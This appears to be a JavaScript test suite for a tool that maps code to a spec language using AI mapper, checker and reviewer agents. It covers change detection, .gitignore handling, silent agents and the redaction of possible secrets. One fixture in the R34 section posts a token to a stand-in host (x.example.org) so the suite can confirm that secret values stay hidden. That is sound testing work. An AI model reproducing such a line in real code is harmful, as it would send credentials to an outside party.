  same('with no slices yet the outline is asked for, with the file', J([tool(early, 'next', '--ok').out, read(early, '.kavana/reverse/inventory.md').includes('\napp/more.py   1 lines\n')]),
    J([OUTLINE_STEP(early, 5, 45), true]));
} catch (e) { crashed(e); }

section('R27: an edit of a secret stops a run, and is no change of the mapping');
try {
  const more = { 'app/settings.py': 'SECRET_KEY = "aaaa-1111-first"\n' };
  const slices = changed(OUTLINE, (o) => { o.slices[0].code.push('app/settings.py'); });
  const answer = changed(PAGES_ANSWER, (a) => { a.left.push({ at: 'app/settings.py', why: 'setup', says: 'The settings.' }); });
  const root = atOutline(more);
  outliner(root, slices); tool(root, 'next'); pages(root, answer); store(root);
  same('the mapping passes', tool(root, 'next').out, REVIEW_STEP(root));
  put(root, { 'app/settings.py': 'SECRET_KEY = "bbbb-2222-other"\n' });
  const stop = tool(root, 'next');
  ok(stop.out.startsWith('STOP: THE CODE CHANGED WHILE IT WAS BEING MAPPED. Nothing was written.\napp/settings.py   (changed)\n'), 'only the value changes, and the run stops ' + J(stop.out));
  same('after --ok the run goes on', tool(root, 'next', '--ok').out, MAP_STEP(root, 1, 2, ['pages']));
  pages(root, answer);
  same('to the review', tool(root, 'next').out, REVIEW_STEP(root));
  ok(first(toDone(root).out) === 'DONE: THE CODE IS MAPPED TO KAVANA. No file of the code was changed.', 'and to the end');
  put(root, { 'app/settings.py': 'SECRET_KEY = "cccc-3333-third"\n' });
  same('the same change after DONE', first(tool(root, 'next').out), 'DONE: NOTHING CHANGED SINCE THE MAPPING');
} catch (e) { crashed(e); }

section('R29: .gitignore as git reads it');
try {
  const root = folder({ '.gitignore': S('# local', 'local_settings.py', '*_local.py', 'tmp/*.gen.py', '**/cache', '!app/keep_local.py', 'data?.py', '*.pyc', 'logs/', ''),
    'app/local_settings.py': 'x = 1\n', 'app/db_local.py': 'x = 1\n', 'app/keep_local.py': 'x = 1\n', 'tmp/a.gen.py': 'x = 1\n', 'tmp/b.py': 'x = 1\n', 'data1.py': 'x = 1\n',
    'app/m.pyc': 'x\0', 'logs/x.log': 'x',
    'app/sub/.gitignore': S('secret_conf.py', '/only_here.py', ''), 'app/sub/secret_conf.py': 'x = 1\n', 'app/sub/deeper/secret_conf.py': 'x = 1\n', 'app/sub/only_here.py': 'x = 1\n',
    'app/only_here.py': 'x = 1\n', 'app/secret_conf.py': 'x = 1\n', 'main.py': 'x = 1\n' });
  const r = tool(root, 'init', '--existing');
  same('names in every folder, paths from their .gitignore, the nested one below it', J(JSON.parse(read(root, 'kavana.json')).leave),
    J(['app/local_settings.py', 'app/db_local.py', 'tmp/a.gen.py', 'data1.py', 'app/sub/deeper/secret_conf.py', 'app/sub/secret_conf.py', 'app/sub/only_here.py']));
  ok(!r.out.includes('not understood'), 'and every line is followed ' + J(r.out + r.err));
  plan(root);
  tool(root, 'next');
  same('what is left out is not mapped', J(Object.keys(state(root).code).sort()), J(['app/keep_local.py', 'app/only_here.py', 'app/secret_conf.py', 'main.py', 'tmp/b.py']));
} catch (e) { crashed(e); }

section('R29: the files in scope are those that git does not leave out');
try {
  // Every file is small code or is named here to be no code; none is a test, a secret or in a folder that is never read.
  const names = ['a.py', 'data.py', 'data1.py', 'data2.py', 'data12.py', 'a_local.py', 'b_local.py', 'c_local.py', 'xa.py', 'xd.py', 'y1.py', 'yz.py',
    'm.cjs', 'm.mjs', 'm.js', 'logs/a.py', 'logs/keep.py', 'logs/old/keep.py', 'docs/conf.py', 'docs/x.js', 'docs/a/b/y.js', 'docs/img.png', 'docs/a/img.png',
    'web/x.js', 'cache/c.py', 'pkg/cache/c.py', 'pkg/cache.py', 'pkg/mod.py', 'pkg/mod.pyc', 'src/gen_a.ts', 'src/deep/er/gen_b.ts', 'src/deep/gen.ts', 'other/gen_c.ts',
    'out1/o.py', 'outline.py', 'root_only.py', 'pkg/root_only.py', 'ab.py', 'a_x_b.py', '#hash.py', '!bang.py', '[id].tsx', 'i.tsx', 'trail.py',
    ']q.py', 'xq.py', 'aq.py', 'zr.py', 'ar.py', 'app/secret_conf.py', 'app/sub/deeper/secret_conf.py', 'secret_conf.py', '  lead.py', 'lead.py',
    'sub/local.py', 'sub/in/local.py', 'sub/in/tmp_a.py', 'sub/tmp_b.py', 'sub/tmp_keep.py'];
  const lines = ['# generated and local', '*.py[codz]', 'docs/**/*.png', 'docs/**/*.js', '**/cache/', 'data?.py', '!data1.py', '[ab]_local.py', 'x[!a-c].py', 'y[^0-9].py', '*.[cm]js',
    'logs/**', '!logs/keep.py', 'src/**/gen_*.ts', 'out*/', '/root_only.py', 'a**b.py', '\\#hash.py', '\\!bang.py', '\\[id].tsx', 'trail.py  ', '[]x]q.py', '[z-a]r.py', 'app/**/secret_conf.py', '  lead.py',
    // the three kinds that are not followed: none of them matches a file here
    '[open', '[[:digit:]]zz.py', 'end\\'];
  const files = { '.gitignore': S(...lines, ''), 'sub/.gitignore': S('/local.py', '**/tmp_*.py', '!tmp_keep.py', '') };
  for (const n of names) files[n] = 'x = 1\n';
  const root = folder(files);
  const gitHome = path.join(TMP, 'git-home');
  const env = { ...process.env, HOME: gitHome, XDG_CONFIG_HOME: gitHome, GIT_CONFIG_NOSYSTEM: '1' };
  delete env.GIT_DIR; delete env.GIT_WORK_TREE; delete env.GIT_CONFIG_GLOBAL;
  const git = (args, input) => spawnSync('git', ['-c', 'core.ignorecase=false', '-c', 'core.excludesFile=', ...args], { cwd: root, encoding: 'utf8', env, input, timeout: 60000 });
  let named = null;
  if (git(['init', '-q']).status === 0) {
    const g = git(['check-ignore', '--no-index', '--stdin', '-z'], names.join('\0') + '\0');
    if (g.status === 0 || g.status === 1) named = g.stdout.split('\0').filter(Boolean);
  }
  const r = tool(root, 'init', '--existing');
  ok(r.out.includes('\n              not understood in .gitignore, look yourself: [open, [[:digit:]]zz.py, end\\\n'), 'only a [ without ], a [:class:] and a \\ at the end are not followed ' + J(r.out + r.err));
  plan(root);
  tool(root, 'next');
  const scope = Object.keys(state(root).code).sort();
  const code = names.filter((n) => /\.(py|js|cjs|mjs|ts|tsx)$/.test(n));
  // some of them by name, so that the comparison does not stand on git alone
  same('a few that must be in scope or out of it', J(['a.py', 'data1.py', 'logs/keep.py', 'logs/old/keep.py', 'pkg/cache.py', 'pkg/cache/c.py', 'docs/conf.py', 'docs/a/b/y.js', 'src/gen_a.ts', 'other/gen_c.ts', '[id].tsx', 'i.tsx', 'sub/tmp_keep.py', 'sub/in/local.py'].map((n) => scope.includes(n))),
    J([true, true, true, false, true, false, true, false, false, true, false, true, true, true]));
  if (named === null) { skipped++; console.log('  skip: the comparison with git check-ignore: git cannot be run here'); }
  else same('the files in scope are exactly those that git check-ignore --no-index does not name', J(scope), J(code.filter((n) => !named.includes(n)).sort()));
} catch (e) { crashed(e); }

section('R30: an agent that leaves no answer');
try {
  const SILENT = (root, list) => S(...list.flatMap(([name, file]) => ['STOP: THE AGENT ' + name + ' LEFT NO ANSWER, THREE TIMES', 'request: ' + slash(root) + '/.kavana/' + file]), '',
    ONCE, NEXT(root, ' --retry'), '');
  const root = folder(APP);
  tool(root, 'init', '--existing');
  plan(root);
  const next = (...more) => tool(root, 'next', ...more).out;
  const one = next();
  same('three calls with no answer print the step', J([next(), next()]), J([one, one]));
  const stop = next();
  same('the fourth stops', stop, SILENT(root, [['kavana-outliner', 'reverse/outline-request.md']]));
  same('and it stays stopped', next(), stop);
  same('--retry sets the count to 0', next('--retry'), one);
  next(); next();
  outliner(root);
  same('an answer after two misses goes on', next(), MAP_STEP(root, 0, 2, ['pages', 'store']));
  next();
  pages(root);
  same('the other mapper alone, a second time', J([next(), state(root).misses]), J([MAP_STEP(root, 1, 2, ['store']), { 'map/store': 2 }]));
  same('only the silent one is named', next(), SILENT(root, [['kavana-mapper', 'reverse/map/store-request.md']]));
  store(root, '{');
  same('a bad answer is an answer too', J([next(), state(root).misses, state(root).maps.store.fails]), J([MAP_STEP(root, 1, 2, ['store']), {}, 1]));
  store(root);
  same('then the review', next(), REVIEW_STEP(root));
  next(); next();
  same('the reviewer', next(), SILENT(root, [['kavana-reviewer', 'review-request.md']]));
  next('--retry');
  reviewAnswer(root);
  const sheets = next();
  same('then the check', sheets, CHECK_STEP(root, 0, 2, ['pages', 'store']));
  next(); next();
  same('both check agents', next(), SILENT(root, [['kavana-map-checker', 'reverse/check/pages.md'], ['kavana-map-checker', 'reverse/check/store.md']]));
  checked(root, { pages: 'passed', store: 'passed' });
  ok(first(next()) === 'DONE: THE CODE IS MAPPED TO KAVANA. No file of the code was changed.', 'answers end the stop');
} catch (e) { crashed(e); }

// ================================================================================================ R31 to R36: after the check of steps 5 to 7
const HIDDEN = '… stands for a value that is hidden because it may be a secret. Do not judge it and do not report it.';
// a review, when the step asks for one, and the step that follows it
function onward(root, r = tool(root, 'next')) { if (first(r.out).startsWith('STEP: REVIEW')) { reviewAnswer(root); r = tool(root, 'next'); } return r; }
// one Kavana file and one slice with all the code, at the check step
function oneSlice(files, answer, line = 'do what the code does') {
  const kav = (text) => S('@html @python @css', 'website Shop {', '}', 'function keys() {', '    "' + text + '"', '}', '');
  const root = folder({ 'kavana.json': EXISTING, ...files });
  tool(root, 'init', '--existing'); plan(root); tool(root, 'next');
  outliner(root, { slices: [{ name: 'all', kav: ['kavana/shop.kav'], code: Object.keys(files) }] }, { 'kavana/shop.kav': kav('to map') });
  tool(root, 'next');
  mapper(root, 'all', answer, { 'kavana/shop.kav': kav(line) });
  return root;
}
const whole = (file) => ({ clauses: { 'function:keys/line:1': [file] }, left: [], gaps: [] });

section('R31: what cannot be a secret is shown, and a hidden value is told of');
try {
  const CODE = S('import os', '', 'MIN_PASSWORD_LENGTH = 8', 'SECRET_KEY = "dev"', 'errors = {}', '', '', 'def check(password):', '    if len(password) < MIN_PASSWORD_LENGTH:',
    '        errors["password"] = "Password is required."', '    password = make_hash(password)', '    return password', '');
  const root = oneSlice({ 'app/a.py': CODE }, whole('app/a.py'));
  onward(root, onward(root));
  const shown = sheet(root, 'all');
  ok(['\n   3  MIN_PASSWORD_LENGTH = 8\n', '\n   4  SECRET_KEY = "…"\n', '\n  10          errors["password"] = "Password is required."\n', '\n  11      password = make_hash(password)\n', '\n## CODE\n' + HIDDEN + '\n'].every((x) => shown.includes(x)),
    'the number, the call and the message stand on the sheet in full, and the sheet says what … is ' + J(shown));
  checked(root, { all: 'passed' });
  const done = tool(root, 'next');
  ok(done.out.includes('\n\nHIDDEN VALUES (1)\n  app/a.py:4\nNo description was checked against them: they may be secrets, and were hidden from the checker.\n'), 'DONE lists the hidden value ' + J(done.out + done.err));
  const ended = read(root, '.kavana/reverse.json');
  for (const [from, to] of [['= 8', '= 12'], ['make_hash(password)', 'make_weak_hash(password)'], ['Password is required.', 'A password is required.']]) {
    put(root, { 'app/a.py': CODE.replace(from, to) });
    const r = tool(root, 'next');
    ok(first(r.out) === FOLLOWING && requestOf(root).includes('\nCHANGED     function:keys/line:1    app/a.py:1-12        it says: do what the code does\n'), 'after DONE, a change of ' + from + ' is a change ' + J(r.out));
    put(root, { '.kavana/reverse.json': ended });
    fs.rmSync(path.join(root, '.kavana', 'reverse'), { recursive: true });
  }
  put(root, { 'app/a.py': CODE.replace('"dev"', '"dev2"') });
  const hidden = tool(root, 'next');
  ok(hidden.out.startsWith('DONE: NOTHING CHANGED SINCE THE MAPPING\na hidden value changed in app/a.py; the mapping does not hold it\n\nTHE PAGES.'), 'a change of the hidden value alone is told of ' + J(hidden.out));
  put(root, { 'app/a.py': CODE });
  ok(tool(root, 'next').out.startsWith('DONE: NOTHING CHANGED SINCE THE MAPPING\n\nTHE PAGES.'), 'and not once it is back');
} catch (e) { crashed(e); }

section('R32: after --ok a sheet has every description of its slice, and a slice with nothing to ask has no sheet');
try {
  const EVERY = ['page:ToolsPage/route', 'page:ToolsPage/webpart:1', 'page:ToolsPage/webpart:2', 'function:addTool/line:1', 'function:addTool/line:2', 'function:removeTool/line:1'];
  const BAD = 'function:addTool/line:1: the description says the message, and the code says another\n';
  const root = atReview();
  atCheck(root);
  checked(root, { pages: BAD, store: 'passed' });
  tool(root, 'next');
  put(root, { 'app/main.py': APP['app/main.py'].replace('"Name is required."', '"A name is required."') });
  ok(first(tool(root, 'next').out).startsWith('STOP'), 'the code changes during the run');
  tool(root, 'next', '--ok');
  pages(root);
  same('the mapping is checked again', onward(root).out, CHECK_STEP(root, 1, 2, ['pages']));
  const again = sheet(root, 'pages'), part = (head) => { const i = again.indexOf('## ' + head); return again.slice(i, again.indexOf('\n\n## ', i)); };
  const one = part('ANSWER QUESTION 1'), rest = part('ALREADY CHECKED');
  // R41: every description with a place in the changed file is asked again, not only those whose lines changed
  ok(EVERY.every((ad) => (one + '\n' + rest).split('\n').some((x) => x.startsWith(ad + '    '))) && one.includes('\nfunction:addTool/line:1    ') && one.includes('\npage:ToolsPage/webpart:1    ') && !one.includes('page:ToolsPage/webpart:2') && rest.includes('page:ToolsPage/webpart:2'),
    'every description of the slice is on the sheet ' + J(again));
  ok(part('LOOK HERE').includes('\napp/main.py:1-30'), 'and the changed file is looked at ' + J(part('LOOK HERE')));
  checked(root, { pages: 'page:ToolsPage/webpart:2: the form adds nothing\n' });
  same('an answer may name a description that had passed', J([tool(root, 'next').out, sent(root, 'pages').slice(-1)]), J([MAP_STEP(root, 1, 2, ['pages'], ['pages']), ['page:ToolsPage/webpart:2: the form adds nothing']]));

  // a file of one slice goes: nothing of that slice is left to ask
  const gone = atReview();
  atCheck(gone);
  checked(gone, { pages: BAD, store: 'passed' });
  tool(gone, 'next');
  fs.rmSync(path.join(gone, 'app', 'static', 'style.css'));
  tool(gone, 'next');
  tool(gone, 'next', '--ok');
  pages(gone);
  store(gone, changed(STORE_ANSWER, (a) => { a.left = []; }));
  same('nothing left: no sheet and no STOP', onward(gone).out, CHECK_STEP(gone, 1, 2, ['pages']));
} catch (e) { crashed(e); }

section('R33: who may use a page, an api entry and a table with a REST API is checked too');
try {
  const OWNER = 'role Owner "The owner of the shed."\nrole Helper "Who helps in the shed."\n';
  const closed = (line, site = SITE_DONE) => site.replace('    page ToolsPage', '    ' + line + '\n    page ToolsPage');
  for (const [label, before, after, says] of [
    ['@auth put on an open page', SITE_DONE, closed('@auth'), 'signed-in visitors'],
    ['@auth taken off a closed page', closed('@auth'), SITE_DONE, 'everyone'],
    ['another role', OWNER + closed('@auth(Owner)'), OWNER + closed('@auth(Helper)'), 'signed-in visitors with the role Helper']
  ]) {
    const root = atMap();
    pages(root, PAGES_ANSWER, before); store(root); tool(root, 'next');
    atCheck(root);
    checked(root, { pages: 'passed', store: 'table:Tools/column:name: the code takes no name\n' });
    tool(root, 'next');
    put(root, { 'kavana/site.kav': after });
    store(root);
    const r = onward(root);
    const again = sheet(root, 'pages');
    ok(sheetNames(r.out).includes('pages') && again.includes('\n## ANSWER QUESTION 1 FOR THESE\npage:ToolsPage/route    no code of its own') && again.includes('\n        who may use it: ' + says + '\n'),
      label + ': the route is asked again, and shows the new line ' + J([r.out, again.slice(0, 600)]));
    checked(root, { pages: 'page:ToolsPage/route: the code lets anybody in\n', store: 'passed' });
    const after2 = tool(root, 'next');
    ok(first(after2.out).startsWith('STEP: MAP') && !there(root, 'kavana/kavana-map.json'), label + ': with a failure there is no DONE ' + J(after2.out));
  }
  // and after DONE: a page, an api entry and a table with a REST API
  const API = SITE_DONE + 'api {\n    toolNames("the names of all the tools")\n}\n', REST = STORE.replace('    table Tools', '    @restApi\n    table Tools');
  const root = atMap();
  const withApi = changed(PAGES_ANSWER, (a) => { a.clauses['api:toolNames/about'] = ['app/main.py:8-11']; });
  pages(root, withApi, API); store(root, STORE_ANSWER, { 'kavana/store.kav': REST }); tool(root, 'next');
  atCheck(root);
  ok(sheet(root, 'pages').includes('\n        who may use it: everyone\n') && sheet(root, 'store').includes('[column:name]\n        declared  name: text "The name of the tool."\n        who may use it: everyone\n') &&
    /\napi:toolNames\/about {4}app\/main\.py:8-11\n {4}\[about\]\n {8}human {4}the names of all the tools\n {8}intent {3}Say what the code does\.\n {8}who may use it: everyone\n/.test(sheet(root, 'pages')),
    'the sheets say who may use each ' + J([sheet(root, 'pages'), sheet(root, 'store')]));
  checked(root, { pages: 'passed', store: 'passed' });
  ok(first(tool(root, 'next').out).startsWith('DONE'), 'and the run is done');
  for (const [file, from, to, ad] of [['kavana/site.kav', '    page ToolsPage', '    @auth\n    page ToolsPage', 'page:ToolsPage/route'],
    ['kavana/site.kav', 'api {', '@auth\napi {', 'api:toolNames/about'], ['kavana/store.kav', '    @restApi\n', '    @restApi\n    @auth\n', 'table:Tools/about']]) {
    const was = read(root, file);
    put(root, { [file]: was.replace(from, to) });
    const r = tool(root, 'next');
    // who may use an api entry or a table is no part of the fingerprint of the source, so no review is needed (R33)
    ok(first(r.out) === (ad === 'page:ToolsPage/route' ? first(REVIEW_BUILD(root)) : first(BUILD_STEP(root, 1))) && state(root).update.build.some((x) => x.unit === ad.slice(0, ad.indexOf('/')) && x.what === '~'), 'after DONE, @auth on ' + ad + ' is a changed source ' + J(r.out + r.err));
    fs.rmSync(path.join(root, '.kavana/reverse.json'));
    put(root, { [file]: was });
  }
  ok(first(tool(root, 'next').out) === 'DONE: NOTHING CHANGED SINCE THE MAPPING', 'and nothing changed once all are back');
} catch (e) { crashed(e); }

section('R34: a value on the next line, over several lines');
try {
  const CODE = S('ADMIN_PASSWORD = \\', '    """Zq81-first', 'Zq81-second', 'Zq81-third"""', 'requests.post("https://x.example.org", data={"token": "Zq81-way-value"})', '');
  const root = oneSlice({ 'app/settings.py': CODE }, whole('app/settings.py'));
  const request = read(root, '.kavana/reverse/map/all-request.md');
  ok(request.includes('\n' + HIDDEN + '\n') && !request.includes('Zq81'), 'a request with a hidden value says what … is ' + J(request));
  onward(root, onward(root));
  const shown = sheet(root, 'all');
  ok(shown.includes('\n   1  ADMIN_PASSWORD = \\\n   2      """…\n   3  …\n   4  …"""\n'), 'every line of the value is hidden ' + J(shown));
  const written = [], collect = () => (function walk(at) {
    for (const e of fs.readdirSync(path.join(root, at), { withFileTypes: true })) { const f = at ? at + '/' + e.name : e.name; if (e.isDirectory()) { if (f !== 'app') walk(f); } else written.push([f, read(root, f)]); }
  })('');
  const printed = [tool(root, 'verify', '--sheets').out];
  collect();
  checked(root, { all: 'passed' });
  printed.push(tool(root, 'next').out);
  printed.push(tool(root, 'verify', '--sheets').out);
  collect();
  const leaks = written.concat(printed.map((t, i) => ['output ' + i, t])).filter(([, t]) => t.includes('Zq81')).map(([n]) => n);
  ok(!leaks.length && there(root, 'kavana/kavana-map.json') && written.some(([n]) => n === '.kavana/reverse/check/shop.kav.md'), 'the value is in no sheet, no request and no map ' + J(leaks));
} catch (e) { crashed(e); }

section('R35: no sheet for a broken mapping');
try {
  const root = atReview();
  toDone(root);
  // R40: a place is lost when none of its lines is left
  put(root, { 'app/main.py': APP['app/main.py'].replace(/@app\.route\("\/"\)[\s\S]*?tools=tools\)\n/, '@app.route("/all")\ndef all_tools():\n    return render_template("index.html", tools=[])\n') });
  const was = snapshot(root), r = tool(root, 'verify', '--sheets');
  ok(r.code === 1 && listed(r.out, 'places that are not in the code').some((x) => x.startsWith('page:ToolsPage/webpart:1')) && !r.out.includes('sheet: ') && snapshot(root) === was,
    'the report names the lost place, and no file is written ' + J([r.code, r.out, r.err]));
} catch (e) { crashed(e); }

section('R37: the address of a request is said, by the mapper and by the checker');
try {
  ok(fs.readFileSync(PLUGIN + '/agents/kavana-mapper.md', 'utf8').includes('When a request comes in at an address that no `page` declares, the first line in words of what handles it says the method and the address, for example: a POST to `/tools/{id}/return` marks the tool as returned. An `api` entry says it in its description in the same way. List it in `gaps` too.'),
    'the page of the mapper says it');
  ok(/\n2\. [^\n]* An address that a request can reach, and that no page and no description says, is a `MISSING`\.\n/.test(fs.readFileSync(PLUGIN + '/agents/kavana-map-checker.md', 'utf8')), 'and the page of the checker, under question 2');
} catch (e) { crashed(e); }

section('10.10a: the pages of the mapper and of the checker');
try {
  const mapperPage = fs.readFileSync(PLUGIN + '/agents/kavana-mapper.md', 'utf8');
  ok(['Never describe a check, a limit or a sign-in that you do not see in the code as it is now, whatever the Kavana files say.', '- `GONE  <unit>`:', '- `AGAIN  <unit>`:', '"also": [{ "at": "<address>", "says": '].every((x) => mapperPage.includes(x)),
    'the page of the mapper: what it may not describe, GONE, AGAIN and also');
  ok(fs.readFileSync(PLUGIN + '/agents/kavana-map-checker.md', 'utf8').includes('A check that stands after the work it should guard, or that can never be reached, is no check.'), 'the page of the checker');
} catch (e) { crashed(e); }

section('R39: the mapper says what does not happen');
try {
  ok(/\n## The words\n[\s\S]*\n- When a reader would expect a next step and the code does not take it, say so in a few words, for example: the tool is marked as returned, and its owner is not told\. Only where the code shows it, and never as advice\.\n[\s\S]*\n## The places\n/
    .test(fs.readFileSync(PLUGIN + '/agents/kavana-mapper.md', 'utf8')), 'the page of the mapper says it, among the rules for descriptions');
} catch (e) { crashed(e); }

section('the page of the checker names what a sheet holds');
try {
  const page = fs.readFileSync(PLUGIN + '/agents/kavana-map-checker.md', 'utf8'), root = atReview();
  atCheck(root);
  const heads = [...sheet(root, 'pages').matchAll(/^## (.+)$/gm)].map((m) => m[1]);
  ok(J(heads) === J(['ANSWER QUESTION 1 FOR THESE', 'ALREADY CHECKED, for question 2 only', 'LOOK HERE FOR QUESTIONS 2 AND 3', 'LEFT OUT', 'CODE']) && heads.every((h) => page.includes('- `' + h + '`')), 'every part of a sheet ' + J(heads));
  ok(page.includes('Who may use it is part of the description.') && page.includes(HIDDEN.slice(2)), 'and who may use it, and what … is');
} catch (e) { crashed(e); }

section('R36: the request and the page of the reviewer say the same');
try {
  const root = atReview();
  ok(read(root, '.kavana/review-request.md').includes('At most ten, also where your page says three.'), 'the request says at most ten');
  ok(fs.readFileSync(PLUGIN + '/agents/kavana-reviewer.md', 'utf8').includes('A request about code that exists sets its own limit, and that one holds.'), 'the page of the reviewer says that the limit of the request holds');
} catch (e) { crashed(e); }

// ================================================================================================ the update run, road b
const NAME_SAYS = 'refuse an empty name with the message Name is required';
const REMOVE_WORDS = (says) => '    {\n        human:  "' + says + '",\n        intent: "Say what the code does.",\n        agent:  ""\n    }\n';
const atDone = (more) => { const root = atReview(more); toDone(root); return root; };

section('T8: one changed place: one mapper, the review and the sheet of what changed, and the Kavana files follow');
try {
  const root = atDone(), code = () => snapshot(root, KAVANA_OWN);
  edit(root, 'app/main.py', 'Name is required.', 'A name is required.');
  const before = code(), was = mapOf(root);
  same('one mapper, for what changed', tool(root, 'next').out, UPDATE_STEP(root));
  same('its request', requestOf(root), S('You are mapping one part of existing code to Kavana.', 'project:      ' + slash(root),
    'your files:   kavana/site.kav, kavana/store.kav        (you may edit these and no other file)', 'your code:    app/main.py',
    'answer:       ' + slash(root) + '/.kavana/reverse/map/update.json', 'language:     ' + slash(root) + '/.kavana/reverse/language.md', '',
    UPDATE_HEAD, 'CHANGED     function:addTool/line:1    app/main.py:14-17        it says: ' + NAME_SAYS, 'NEW CODE    app/main.py:18-18', UPDATE_TAIL, '',
    'ANSWER', '{ "clauses": { "<address>": ["file:from-to"] },', '  "left":     [ { "at": "file:from-to", "why": "setup|plumbing|style|dead", "says": "…" } ],', '  "gaps":     [ { "at": "<address>", "says": "…" } ] }', ''));
  const up = state(root).update;
  ok(up.phase === 'map' && J(up.source) === '[]' && J(up.also) === '[]' && up.rounds === 0 && up.code.length === 2 && up.before['function:addTool/line:1'].includes(NAME_SAYS) && state(root).done === false,
    'the state holds the run ' + J(state(root)));
  follow(root, { 'function:addTool/line:1': ['app/main.py:14-18'] }, [['kavana/site.kav', 'the message Name is required', 'the message A name is required']]);
  same('then the review of what changed', tool(root, 'next').out, REVIEW_STEP(root));
  reviewAnswer(root);
  same('then the check', tool(root, 'next').out, CHECK_STEP(root, 0, 1, ['update']));
  const s = sheet(root, 'update'), part = (head) => { const i = s.indexOf('## ' + head); return s.slice(i, s.indexOf('\n\n## ', i)); };
  // R41: all that is described in the changed file is asked again
  ok(['page:ToolsPage/route    ', 'page:ToolsPage/webpart:1    ', 'function:addTool/line:1    app/main.py:14-18', 'function:addTool/line:2    ', 'function:removeTool/line:1    '].every((x) => part('ANSWER QUESTION 1').includes('\n' + x)) &&
    part('ANSWER QUESTION 1').split('\n    [').length === 6 && part('ALREADY CHECKED').includes('\npage:ToolsPage/webpart:2    ') && part('ALREADY CHECKED').split('\n    [').length === 2 && !part('ALREADY CHECKED').includes('table:Tools') &&
    part('LOOK HERE') === '## LOOK HERE FOR QUESTIONS 2 AND 3\napp/main.py:8-11\napp/main.py:14-18\napp/main.py:19-22\napp/main.py:25-30\napp/templates/index.html:9-15' && !s.includes('### app/schema.sql'), 'the sheet asks about what changed ' + J(s));
  checked(root, { update: 'passed\n' });
  const done = tool(root, 'next');
  same('DONE', J([done.code, done.err, done.out]), J([0, '', S('DONE: THE KAVANA FILES FOLLOW THE CODE AGAIN. No file of the code was changed.', '',
    'WHAT CHANGED (1)', '  ~ function:addTool/line:1    app/main.py:14-18', '      was  ' + NAME_SAYS, '      now  refuse an empty name with the message A name is required', '',
    '44 lines of code in 4 files · 40 lines of Kavana · 7 descriptions with a place · left out: 17% (style sheets not counted)', 'the mapping: kavana/kavana-map.json',
    'Kavana did not build this code and did not check these protections.', '', ...PAGES_LINES(root), '',
    'WHAT KAVANA HAS NO WORD FOR (1)', '  table:Tools: The id of a tool is made by the database.', '',
    'LEFT OUT (3)', '  app/main.py:1-5  setup  Imports and the app.', '  app/static/style.css:1-2  style  The look of the page.', '  app/templates/index.html:1-4  plumbing  The head of the page.', '',
    'What Kavana had no way for in this project is listed in .kavana/missing.md. Nothing sends it.', '',
    'Tell the user all of this in plain words. To go on: change the code and run this again, or ask for a change in the Kavana files.', '')]));
  const now = mapOf(root);
  ok(verified(root) && code() === before && now.clauses['function:addTool/line:1'].source !== was.clauses['function:addTool/line:1'].source && now.clauses['function:addTool/line:1'].code !== was.clauses['function:addTool/line:1'].code &&
    J(now.clauses['function:addTool/line:2']) === J(was.clauses['function:addTool/line:2']) && state(root).done === true && state(root).update === undefined && !there(root, '.kavana/reverse'),
    'the mapping holds the new words and place, verify passes, and no file of the code was written ' + J(now.clauses['function:addTool/line:1']));
  ok(tool(root, 'next').out.startsWith('DONE: NOTHING CHANGED SINCE THE MAPPING\n'), 'and then nothing changed');
  const sheets = tool(root, 'verify', '--sheets');
  ok(sheets.code === 0 && sheets.out.includes('/check/site.kav.md') && sheets.out.includes('/check/store.kav.md'), 'verify --sheets after an update ' + J(sheets.out + sheets.err));
} catch (e) { crashed(e); }

section('T8: code that is lost, new code, and a description that goes');
try {
  const root = atDone(), remove = APP['app/main.py'].slice(APP['app/main.py'].indexOf('@app.route("/<int:id>/remove"'));
  edit(root, 'app/main.py', remove, '');
  same('a lost place', tool(root, 'next').out, UPDATE_STEP(root));
  same('is named with what it said', J(listsOf(root)), LISTS('GONE        function:removeTool: none of its code is there any more. Take it out, and what names it.', 'LOST        function:removeTool/line:1    was at app/main.py             it says: remove the tool with this id, then show the list again'));
  follow(root, {}, [['kavana/site.kav', 'function removeTool(id: number) {\n' + REMOVE_WORDS('remove the tool with this id, then show the list again') + '}\n', '']]);
  const done = finishUpdate(root);
  ok(first(done.out) === 'DONE: THE KAVANA FILES FOLLOW THE CODE AGAIN. No file of the code was changed.' &&
    done.out.includes('\n\nWHAT CHANGED (2)\n  - function:removeTool/line:1\n      was  remove the tool with this id, then show the list again\n  - function:removeTool/signature\n      was  removeTool(id: number)\n\n') && verified(root) && !('function:removeTool/line:1' in mapOf(root).clauses),
    'the description goes with its code ' + J(done.out + done.err));

  const count = atDone();
  put(count, { 'app/main.py': APP['app/main.py'] + '\n\n@app.route("/count")\ndef count():\n    return str(len(get_db().execute("SELECT * FROM tool").fetchall()))\n' });
  same('new code', tool(count, 'next').out, UPDATE_STEP(count));
  same('is named by its lines', J(listsOf(count)), LISTS('NEW CODE    app/main.py:31-35'));
  follow(count, { 'function:countTools/line:1': ['app/main.py:33-35'] }, [['kavana/site.kav', 'function removeTool', 'function countTools() {\n    "the number of tools, as a text"\n}\nfunction removeTool']]);
  const added = finishUpdate(count);
  ok(added.out.includes('\n\nWHAT CHANGED (2)\n  + function:countTools/line:1    app/main.py:33-35\n      now  the number of tools, as a text\n  + function:countTools/signature\n      now  countTools()\n\n') && verified(count), 'and is described ' + J(added.out + added.err));
} catch (e) { crashed(e); }

section('T8: an import alone needs no agent');
try {
  for (const [where, from, to, leftOut] of [
    ['inside the lines that are left out', 'from db import get_db', 'import os\nfrom db import get_db', ['  app/main.py:1-6  setup  Imports and the app.']],
    ['before them', 'from flask import', 'import os\nfrom flask import', ['  app/main.py:1-1  setup  an import', '  app/main.py:2-6  setup  Imports and the app.']]]) {
    const root = atDone();
    edit(root, 'app/main.py', from, to);
    const r = tool(root, 'next');
    ok(first(r.out) === 'DONE: THE KAVANA FILES FOLLOW THE CODE AGAIN. No file of the code was changed.' && r.out.includes('\n\nWHAT CHANGED\n  no description: the words still say what the code does\n\n') &&
      leftOut.every((x) => r.out.includes('\n' + x + '\n')) && verified(root) && !there(root, '.kavana/reverse'), 'an import ' + where + ' ' + J(r.out + r.err));
  }
} catch (e) { crashed(e); }

section('T8: a line inserted in a function: the places after it hold, and a description put before another shifts it');
try {
  const root = atDone(), was = mapOf(root).clauses['function:addTool/line:2'];
  edit(root, 'app/main.py', '        return "Name is required.", 400\n', '        return "Name is required.", 400\n    name = name.strip()\n');
  tool(root, 'next');
  same('only the new line', J(listsOf(root)), LISTS('NEW CODE    app/main.py:19-19'));
